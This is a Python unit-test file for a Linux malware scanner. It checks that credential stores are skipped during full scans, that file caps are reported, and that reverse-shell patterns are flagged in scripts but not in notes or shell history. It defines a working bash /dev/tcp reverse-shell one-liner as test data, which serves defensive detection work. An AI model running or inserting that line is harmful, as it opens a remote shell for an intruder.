"""Claude audit (Dec 7): full-scan coverage and Guardian's self-generated false alarms.

- AGY's 2,500-file full-scan benchmark opened ~/.local/share/kwalletd and keyrings files, so Guardian's own
  realtime monitor raised `realtime_password_access` against Guardian's own scan worker.
- The full scan stopped at 2,500 files and 400 entries per folder, silently.
- Reverse-shell text patterns matched Markdown notes and shell history (7 false positives).
"""
from __future__ import annotations

import os
import tempfile
import unittest
from pathlib import Path
from unittest.mock import patch

from yaver_linux.agent.guardian_feeds import EICAR_TEST_STRING
from yaver_linux.agent.guardian_scanner import run_targeted_file_scan, scan_single_file

REVSHELL = "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n"


class ScanScopeTests(unittest.TestCase):
    def setUp(self):
        self.td = tempfile.TemporaryDirectory()
        self.home = Path(self.td.name)

    def tearDown(self):
        self.td.cleanup()

    def _full(self, **kw):
        with patch("yaver_linux.agent.guardian_scanner.Path.home", return_value=self.home), \
             patch("yaver_linux.agent.guardian_scanner.user_downloads_dir", return_value=self.home / "Downloads"), \
             patch("yaver_linux.agent.guardian_scanner.user_desktop_dir", return_value=self.home / "Desktop"), \
             patch("yaver_linux.agent.guardian_scanner.check_rootkit_and_persistence_indicators",
                   return_value={"indicators": [], "scope_note_tr": ""}):
            return run_targeted_file_scan("full", use_worker=False, **kw)

    def _scanned_paths(self, **kw):
        seen: list[str] = []
        with patch("yaver_linux.agent.guardian_scanner.scan_single_file",
                   side_effect=lambda fp, **k: seen.append(str(fp))):
            res = self._full(**kw)
        return res, seen

    def test_credential_stores_are_never_opened_by_the_scanner(self):
        for rel in (".local/share/kwalletd/kdewallet.kwl", ".local/share/keyrings/user.keystore",
                    ".ssh/id_ed25519", ".gnupg/pubring.kbx",
                    ".config/BraveSoftware/Brave-Browser/Default/Cookies"):
            f = self.home / rel
            f.parent.mkdir(parents=True, exist_ok=True)
            f.write_text("secret")
        (self.home / "Documents").mkdir()
        (self.home / "Documents" / "not.txt").write_text("hello")
        res, seen = self._scanned_paths()
        self.assertEqual([Path(p).name for p in seen], ["not.txt"], seen)
        self.assertGreaterEqual(res["skipped_credential_stores"], 4)

    def test_full_scan_is_not_silently_cut_at_2500_files_or_400_entries(self):
        d = self.home / "Documents"
        d.mkdir()
        for i in range(2700):
            (d / f"f{i:04d}.txt").write_text("x")
        res, seen = self._scanned_paths()
        self.assertEqual(len(seen), 2700)
        self.assertFalse(res["limit_reached"])

    def test_explicit_cap_is_reported(self):
        d = self.home / "Documents"
        d.mkdir()
        for i in range(30):
            (d / f"f{i:02d}.txt").write_text("x")
        res, seen = self._scanned_paths(max_files=10)
        self.assertEqual(len(seen), 10)
        self.assertTrue(res["limit_reached"])


class ScriptPatternScopeTests(unittest.TestCase):
    def setUp(self):
        self.td = tempfile.TemporaryDirectory()
        self.d = Path(self.td.name)

    def tearDown(self):
        self.td.cleanup()

    def _w(self, name, text, mode=0o644):
        p = self.d / name
        p.write_text(text)
        os.chmod(p, mode)
        return p

    def test_notes_and_shell_history_are_not_reverse_shells(self):
        self.assertIsNone(scan_single_file(self._w("NOTLAR.md", "# Pentest notu\n" + REVSHELL)))
        self.assertIsNone(scan_single_file(self._w(".bash_history", REVSHELL)))
        self.assertIsNone(scan_single_file(self._w(".zsh_history", REVSHELL)))

    def test_scripts_and_executables_still_match(self):
        for p in (self._w("x.sh", REVSHELL), self._w("run", "#!/bin/sh\n" + REVSHELL),
                  self._w("payload", REVSHELL, 0o755), self._w("indir.desktop", "[Desktop Entry]\n" + REVSHELL)):
            hit = scan_single_file(p)
            self.assertIsNotNone(hit, p.name)
            self.assertEqual(hit["rule_id"], "malware_pattern_match")

    def test_eicar_is_detected_in_any_file_type(self):
        hit = scan_single_file(self._w("readme.md", EICAR_TEST_STRING))
        self.assertEqual(hit["rule_id"], "malware_eicar_test")


if __name__ == "__main__":
    unittest.main()
